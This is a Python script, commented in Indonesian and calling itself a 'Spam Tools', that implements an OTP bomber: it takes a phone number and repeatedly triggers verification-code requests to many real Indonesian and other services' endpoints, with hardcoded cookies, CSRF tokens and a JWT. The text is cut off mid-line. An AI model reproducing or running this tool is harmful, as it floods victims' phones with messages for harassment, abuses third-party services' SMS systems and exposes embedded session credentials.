import sys          # Untuk fungsi pada terminal, seperti autoketik() dan exit()
import subprocess   # Installing python module within code / script (Tanpa requirements.txt)

try: # Import Module
    import requests # Post, Get, & Put URL API
    import time     # Untuk informasi waktu
    import random   # Untuk random user
    import os       # Untuk "clear" terminal
    import urllib3  # HTTP client untuk Python
    import json     # Agar body requests dapat dilihat dengan cara di print
    import bs4      # Untuk variasi output
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", 'requests'])
    subprocess.check_call([sys.executable, "-m", "pip", "install", 'urllib3'])
    subprocess.check_call([sys.executable, "-m", "pip", "install", 'bs4'])
finally:
    import requests # Post, Get, & Put URL API
    import urllib3  # HTTP client untuk Python
    from bs4 import BeautifulSoup as bs
    
from urllib3.exceptions import *
from bs4 import BeautifulSoup as bs
from pip._vendor.requests import post,get # Bisa langsung "from requests import post,get"

# Inisialisasi Variasi Warna Output Terminal.
hijau   =   "\033[1;92m"
putih   =   "\033[1;97m"
abu     =   "\033[1;90m"
kuning  =   "\033[1;93m"
ungu    =   "\033[1;95m"
merah   =   "\033[1;91m"
biru    =   "\033[1;96m"

# Function ini berfungsi sebagai pengganti print(), agar lebih menarik saat terlihat di terminal.
def autoketik(s):
    for c in s + "\n":
        sys.stdout.write(c)
        sys.stdout.flush()
        time.sleep(0.050)

# Function ini berfungsi sebagai informasi waktu saat pengiriman spam berlangsung.
def countdown(time_sec):
        mins, secs = divmod(time_sec,60)
        timeformat = '\033[1;97m[\033[1;93m•\033[1;97m] Silakan Menunggu Dalam Waktu \033[1;92m{:02d}:{:02d}'.format(mins,secs)
        waktu = time.localtime()
        keterangan_jam = time.strftime("%H:%M:%S", waktu)
        keterangan_tanggal = time.strftime("%d",waktu)
        keterangan_bulan = time.strftime("%B",waktu)
        bulan_bulan = {
        "January"    : 'Januari',
        "February"   : "Februari",
        "March"      : "Maret",
        "April"      : "April",
        "May"        : "Mei",
        "June"       : "Juni",
        "July"       : "Juli",
        "August"     : "Agustus",
        "September"  : "September",
        "October"    : "Oktober",
        "November"   : "November",
        "December"   : "Desember"
        } # Mengubah keterangan bulan menjadi bahasa Indonesia.
        bulan = bulan_bulan.get(keterangan_bulan)
        
        keterangan_tahun = time.strftime("%Y",waktu)

        keterangan_hari = time.strftime("%A",waktu)
        hari_hari = {
        "Sunday"    : 'Minggu',
        "Monday"    : "Senin",
        "Tuesday"   : "Selasa",
        "Wednesday" : "Rabu",
        "Thursday"  : "Kamis",
        "Friday"    : "Jum'at",
        "Saturday"  : "Sabtu"
        } # Mengubah keterangan hari menjadi bahasa Indonesia.
        hari = hari_hari.get(keterangan_hari)
        
        print(f"{timeformat} | {biru}{hari}, {keterangan_tanggal} {bulan} {keterangan_tahun} | {kuning}Waktu {keterangan_jam}",end='\r')
        time.sleep(1)
        time_sec -= 1

def tanya(nomor):
    check_input = 0
    while check_input == 0:            
        a = input(f"""{merah}Apakah Anda ingin mengulangi Spam Tools? y/t 
{putih}Input Anda: {hijau}""")
        if a == "y" or a == "Y":
            check_input = 1
            start(nomor,1)
            break
        elif a == "t" or a == "T":
            check_input = 1
            autoketik(f"{hijau}Berhasil Keluar Dari Tools")
            sys.exit()
            break
        else:
            print ("Masukkan Pilihan Dengan Benar")
            sys.exit

def jam(nomor): # Don't Remove Code !!!!
        autoketik("Program Berjalan!")
        b       =   nomor[1:12] # Contoh: nomor = 89508226367
        c       =   "62" + b    # Contoh: nomor = 6289508226367
        rto     =   0           # Flag ketika memasuki RTO maka akan program akan otomatis menunda proses selama 80 detik
        RTO_flag = 0
        for _ in range(10): # Looping
            try: # requests yang dikomen dapat dibuka komennya sesuai dengan kondisi error (Baca README.md)
                # Tokopedia                             =  requests.post('https://accounts.tokopedia.com/otp/c/ajax/request-wa', headers = {'User-Agent' : "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36",'Accept-Encoding' : 'gzip, deflate','Connection' : 'keep-alive','Origin' : 'https://accounts.tokopedia.com','Accept' : 'application/json, text/javascript, */*; q=0.01','X-Requested-With' : 'XMLHttpRequest','Content-Type' : 'application/x-www-form-urlencoded; charset=UTF-8'}, data = {"otp_type" : "116","msisdn" : nomor,"tk" : re.search(r'\<input\ id=\"Token\"\ value=\"(.*?)\"\ type\=\"hidden\"\>', requests.get('https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn='+nomor+'&ld=https%3A%2F%2Faccounts.tokopedia.com%2Fregister%3Ftype%3Dphone%26phone%3D{}%26status%3DeyJrIjp0cnVlLCJtIjp0cnVlLCJzIjpmYWxzZSwiYm90IjpmYWxzZSwiZ2MiOmZhbHNlfQ%253D%253D', headers = {'User-Agent' : "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36",'Accept-Encoding' : 'gzip, deflate','Connection' : 'keep-alive','Origin' : 'https://accounts.tokopedia.com','Accept' : 'application/json, text/javascript, */*; q=0.01','X-Requested-With' : 'XMLHttpRequest','Content-Type' : 'application/x-www-form-urlencoded; charset=UTF-8'}).text).group(1),"email" : '',"original_param" : "","user_id" : "","signature" : "","number_otp_digit" : "6"}).text
                # Thai_friendly                         =  requests.post("https://www.thaifriendly.com/pl/index.php",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36'},data={'z':'phonelogingetpin','country':'62','number':b,'ppclienttoken':'igq39qdc9rwk2ax1zrgdq'})
                # Shopee_fromme                         =  requests.post("https://shopee.co.id/api/v4/otp/send_vcode", data=({"phone":c,"force_channel":"true","operation":7,"channel":2,"supported_channels":[1,2,3]}), headers={"Host": "shopee.co.id","content-length": "101","sec-ch-ua": '"Google Chrome";v="107", "Chromium";v="107", "Not=A?Brand";v="24"',"sec-ch-ua-mobile": "?1","user-agent": "Mozilla/5.0 (Linux; Android 10; SM-G965F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36","x-api-source": "rweb","content-type": "application/json","accept": "application/json","x-shopee-language": "id","x-requested-with": "XMLHttpRequest","save-data": "on","x-csrftoken": "I8eSRy1l27NAL6ES8c9l05vVmpJMp8wd","sec-ch-ua-platform": "Android","origin": "https://shopee.co.id","sec-fetch-site": "same-origin","sec-fetch-mode": "cors","sec-fetch-dest": "empty","referer": "https://shopee.co.id/buyer/login/otp","accept-encoding": "gzip, deflate, br","accept-language": "en-US,en;q=0.9,id;q=0.8","cookie": "REC_T_ID=e7bfd49e-b230-11ec-bdcc-2cea7f46f39f","cookie": "SPC_F=Yf7DlOX2KwKeJ6yxi33XqWZstVlia8Ij","cookie": "SPC_IA=-1","cookie": "SPC_EC=-","cookie": "SPC_U=-","cookie": "_fbp=fb.2.1648868371205.1740855633","cookie": 'SPC_T_IV="yDpgi7TnevEPzkP6tUtXTA=="',"cookie": 'SPC_T_ID="MJiQC0fDNrknKddvZtgby1td+rfZJY9g2kR201HodwKqnKK2u/tm/10VG/rodYQyTuutTi3ZoC1K1fFgZVax9H9pkCrcszlGYr7eUIjaBPY="',"cookie": "SPC_T_ID=MJiQC0fDNrknKddvZtgby1td+rfZJY9g2kR201HodwKqnKK2u/tm/10VG/rodYQyTuutTi3ZoC1K1fFgZVax9H9pkCrcszlGYr7eUIjaBPY=","cookie": "SPC_T_IV=yDpgi7TnevEPzkP6tUtXTA==","cookie": "_tt_enable_cookie=1","cookie": "_ttp=65634303-9bfb-4128-b793-66cce34fcbcc","cookie": "_gcl_au=1.1.1358726640.1664810870","cookie": "SPC_R_T_IV=yDpgi7TnevEPzkP6tUtXTA==","cookie": "SPC_R_T_ID=MJiQC0fDNrknKddvZtgby1td+rfZJY9g2kR201HodwKqnKK2u/tm/10VG/rodYQyTuutTi3ZoC1K1fFgZVax9H9pkCrcszlGYr7eUIjaBPY=","cookie": "_gcl_aw=GCL.1666763118.Cj0KCQjwkt6aBhDKARIsAAyeLJ2rV2TZKdPuQQnxt_OxJTdoZZL-9DX3JXaP9AN2JH6SNT-XmokLu4gaAvbxEALw_wcB","cookie": "_gac_UA-61904553-8=1.1666763118.Cj0KCQjwkt6aBhDKARIsAAyeLJ2rV2TZKdPuQQnxt_OxJTdoZZL-9DX3JXaP9AN2JH6SNT-XmokLu4gaAvbxEALw_wcB","cookie": "cto_bundle=FuapGV9VSUtwYSUyQjFxcldJS3pyZVpRS2dDNWljMU1iYklGY2o4aUFGN3RzSWZzWW9vR0xWZSUyQnowVWNjZEV1dGxTcWJ6RlI0djFXc29ldW9VYTRGS3A5Z0pTRFdkOWdnSnpSNHluVTBIZFFvQnIzbkw0ZEM4d1IwalljNjRzQ1RMWmsxZXowWm9TUGRoYzJsS0RJWVFLMFRuMElnJTNEJTNE","cookie": "G_ENABLED_IDPS=google","cookie": "SPC_CLIENTID=WWY3RGxPWDJLd0tlixyexcdwhhssnafo","cookie": "__LOCALE__null=ID","cookie": "csrftoken=I8eSRy1l27NAL6ES8c9l05vVmpJMp8wd","cookie": "SPC_SI=BTtfYwAAAAA1eHV3VEhIZaHNGwAAAAAANXVDUE12Vjc=","cookie": "_QPWSDCXHZQA=89e79a95-b4e7-4e2c-ca5f-646b5132e216","cookie": "HAS_BEEN_REDIRECTED=true","cookie": "_med=refer","cookie": "AMP_TOKEN=%24NOT_FOUND","cookie": "_gid=GA1.3.1224422653.1667393966","cookie": "_dc_gtm_UA-61904553-8=1","cookie": "ds=14616a0582a804162b5a32671f5190b6","cookie": "shopee_webUnique_ccd=wLB0rMarsqVlH1GMR3%2BUgQ%3D%3D%7CZHgs7vjE%2B9xeB0uOsISVQi4sKX%2BFUMZF5E8j5UDNn3ARItdtXAzik07aCdbS2nkpD%2B9bLh1c3458he6AyQgYK7HMl8zjcxStCiXH%7CO3uErT4xi%2BKxgDGC%7C06%7C3","cookie": "_ga=GA1.1.1922051288.1652344735","cookie": "_ga_SW6D8G0HXK=GS1.1.1667393964.52.1.1667394162.35.0.0","cookie": "_gali=app"})
                # Klikdoc_from30_cuma_4x                =  requests.post("https://nuubi.herokuapp.com/api/spam/klikdok", data={'number':nomor})
                
                # Harus_gaada_angka_0_triggered         =  json.loads(requests.post('https://apiservice.rupiahcepatweb.com/webapi/v1/request_login_register_auth_code',headers={"accept": "text/html, application/xhtml+xml, application/json, */*","accept-language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7","content-length": "166","content-type": "application/x-www-form-urlencoded; charset=UTF-8","origin": "https://h5.rupiahcepatweb.com","referer": "https://h5.rupiahcepatweb.com/dua2/pages/openPacket/openPacket.html?activityId=11&invite=200219190100215723","sec-fetch-dest": "empty","sec-fetch-mode": "cors","sec-fetch-site": "same-site","user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.132 Safari/537.36"},data={"data":json.dumps({"mobile":nomor,"noise":"1583590641573155574","request_time":"158359064157312","access_token":"11111"})}).text)
                Ktbs                                  =  requests.get(f'https://core.ktbs.io/v2/user/registration/otp/{nomor}')
                Klikwa_XXX                            =  requests.post("https://api.klikwa.net/v1/number/sendotp",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36','Authorization':'Basic QjMzOkZSMzM='},data=json.dumps({"number":"+62"+b}))
                # Payfaz_triggered_trimegah_10xend      =  requests.post('https://sbn.trimegah.id/agent/register/sendOtp',data={ 'noHp':nomor,'email':'yvtix@zx.id' }).text
                # Rupa_rupa_30xend                      =  requests.post("https://wapi.ruparupa.com/auth/generate-otp",headers={"Host":"wapi.ruparupa.com","content-length":"120","sec-ch-ua-mobile":"?0","authorization":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1dWlkIjoiYTQyNDMyZDctZjI5NS00Zjk0LTllYTYtZjlkZmM0ZDgwY2RiIiwiaWF0IjoxNjU3MTI0OTQwLCJpc3MiOiJ3YXBpLnJ1cGFydXBhIn0.4j37JW_U6DVynJ0wCxHmVNI8SbpsaeUgqk3SEihJmvs","content-type":"application/json","x-company-name":"odi","accept":"application/json","user-agent":"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Safari/537.36","user-platform":"desktop","x-frontend-type":"desktop","sec-ch-ua-platform":"Linux","origin":"https://www.ruparupa.com","sec-fetch-site":"same-site","sec-fetch-mode":"cors","sec-fetch-dest":"empty","referer":"https://www.ruparupa.com/verification?page=otp-choices","accept-encoding":"gzip, deflate, br","accept-language":"id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7"},data=json.dumps({"phone":"0"+nomor,"action":"register","channel":"message","email":"","token":"","customer_id":"0","is_resend":0})).text
                Payfaz_XXX                            =  requests.post("https://api.payfazz.com/v2/phoneVerifications",data={"phone":"0"+nomor},headers={"Host": "api.payfazz.com", "content-length": "17", "accept": "*/*", "origin": "https://www.payfazz.com","user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36", "content-type": "application/x-www-form-urlencoded; charset=UTF-8", "referer": "http://www.payfazz.com/register/BEN6ZF74XL", "accept-encoding": "gzip, deflate, br", "accept-language": "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7"}).text
                
                # Jika Nomor Adalah 3 (TRI)             =  requests.post('https://registrasi.tri.co.id/daftar/generateOTP?',data = {'msisdn':nomor})
                # Jika Nomor Adalah XL                  =  json.loads(requests.get('https://m.redbus.id/api/getOtp?number='+nomor+'&cc=62&whatsAppOpted=True',headers={"user-agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.132 Mobile Safari/537.36"}).text)
                # Jika Nomor adalah Telkomsel           =  requests.post('https://api.duniagames.co.id/api/transaction/v1/top-up/transaction/req-otp/',headers={'Host':'api.duniagames.co.id','content-length':'50','accept':'application/json, text/plain, */*','sec-ch-ua-mobile':'?0','save-data':'on','user-agent':'Mozilla/5.0 (Linux; Android 9; SM-T825Y) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.72 Safari/537.36','content-type':'application/json','origin':'https://duniagames.co.id','sec-fetch-site':'same-site','sec-fetch-mode':'cors','sec-fetch-dest':'empty','referer':'https://duniagames.co.id/','accept-encoding':'gzip, deflate, br','accept-language':'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7'},json={"phoneNumber":("0"+b),"inquiryId":"219424679"}).text
                
                # Jika terjadi Request Time Error maka requests perlu dikomen terlebih dahulu, karena terlalu banyak mengirim requests.
                # Alodoc_from30_20x                    =  requests.post("https://nuubi.herokuapp.com/api/spam/alodok", data={"number":nomor}).text
                # Justdial                               =  requests.post(f"https://t.justdial.com/api/india_api_write/10aug2016/sendvcode.php?mobile={nomor}", headers={'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8','Accept-Charset': 'ISO-8859-1,utf-8;q=0.7,*;q=0.3','Accept-Encoding': 'none','Accept-Language': 'en-US,en;q=0.8','Connection': 'keep-alive'})
                SecuredAPI                             =  requests.post(f"https://securedapi.confirmtkt.com/api/platform/register?mobileNumber={nomor}", headers={'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8','Accept-Charset': 'ISO-8859-1,utf-8;q=0.7,*;q=0.3','Accept-Encoding': 'none','Accept-Language': 'en-US,en;q=0.8','Connection': 'keep-alive'})
                Matahari                               =  requests.post("https://www.matahari.com/rest/V1/thorCustomers/registration-resend-otp",headers={"Host":"www.matahari.com","content-length":"76","x-newrelic-id":"Vg4GVFVXDxAGVVlVBgcGVlY=","sec-ch-ua-mobile":"?1","user-agent":"Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36","content-type":"application/json","accept":"*/*","x-requested-with":"XMLHttpRequest","sec-ch-ua-platform":"Android","origin":"https://www.matahari.com","sec-fetch-site":"same-origin","sec-fetch-mode":"cors","sec-fetch-dest":"empty","referer":"https://www.matahari.com/customer/account/create/","accept-encoding":"gzip, deflate, br","accept-language":"id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7"},data=json.dumps({"otp_request":{"mobile_number":nomor,"mobile_country_code":"+62"}})).text
                # GlobalApi_fromKIPASGTS_OTPBOMBER_XXX   =  requests.post('https://global-api.mpl.live/auth/init/otp', headers={'Host': 'global-api.mpl.live','language': 'in','user-agent': 'mpl-android/1000153 (RV-153)','apptype': 'Cash','countrycode': 'ID','countrycallingcode': '0','flavorname': 'production_global_nowtm','buildtype': 'false','islogenabled': 'false','isdevelopmentenabled': 'false','versionname': '1.0.153_MPL_Production_ID_nowtm','buildtime': '20211215_11_23','deviceid': 'a4790cc74c2fefda','osversioncode': '29','osversion': '10','make': 'ROG','model': 'NEWS-VERSION','manufacturer': 'ROG','devicearch': 'armv8l','apktype': 'INDO_IA_NWTM_MISSIONS','deviceidnew': 'a4790cc74c2fefda','countrycodenew': 'ID','cache-control': 'no-cache','content-type': 'application/json; charset=utf-8','content-length': '193','accept-encoding': 'gzip',}, data='{"countryCode":62,"mobileNumber":"' + b + '","referrerCode":"","signUpOfferCode":"","imei":{"imei1":"","imei2":""},"gameId":1000002,"ivbb":"","userUid":"a0861be9-9c71-44ae-b9a2-6a63b8edba48"}').text
                # Bocil                                  =  requests.post("https://bocil.id/mobile/v1/miscallotp_request.php",headers={'user-agent':'okhttp/3.10.0'},data={'user_id':'','language':'in','phone':'62'+b,'device_id':'590bc36d99d6dddb','retry':'0'}).text
                Battlefront                            =  requests.post("https://battlefront.danacepat.com/v1/auth/common/phone/send-code",headers={'user-agent':'Android/9;vivo/vivo 1902;KtaKilat/3.7.5;Device/;Android_ID/590bc36d99d6dddb;Channel/google_play;Ga_ID/bce68810-4f8a-4675-9452-e0d8565c9a50'},data={'mobile_no':b})
                # Omamoriexpress                         =  requests.post("https://omamoriexpress.isellershop.com/services/identity/requestOTP",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36'},data={'destination':'0'+b,'otpLength':'6'})
                # Danafix                                =  requests.post("https://api.danafix.id/mob/client/verification/send",headers={'user-agent':'okhttp/4.2.0'},data='{"client_id":"0%s","guid":"dcd0b4e8-c9f7-4fe2-b66b-5e022a14acb8","type":"new","otp_via_zalo":false}'%b).text
                Pinjamindo                             =  requests.get("https://appapi.pinjamindo.co.id/api/v1/custom/send_verify_code?mobile=62%s&af_id=1603255661130-6766273395770306663&app=pinjamindo&b=vivo&c=GooglePlay&gaid=bce68810-4f8a-4675-9452-e0d8565c9a50&instance_id=eEARw8yXQImtIANt3oU0zh&is_root=0&l=in&m=vivo+1902&os=android&r=9&sdk=28&simulator=0&t=1432349188&v=10011&sign=46565D573B5BB08099A60A3414F265550092E215"%b)
                Jumpstart                              =  requests.post("https://api.jumpstart.id/graphql",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36','content-type':'application/json'},data=json.dumps({"operationName":"CheckPhoneNoAndGenerateOtpIfNotExist","variables":{"phoneNo":"+62"+b},"query":"query CheckPhoneNoAndGenerateOtpIfNotExist($phoneNo: String!) {\n  checkPhoneNoAndGenerateOtpIfNotExist(phoneNo: $phoneNo)\n}\n"}))
                Asani                                  =  requests.post("https://api.asani.co.id/api/v1/send-otp",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36'},data=json.dumps({"phone":"62"+b,"email":"akuntesnuyul@gmail.com"}))
                # Nutriclub                              =  requests.post("http
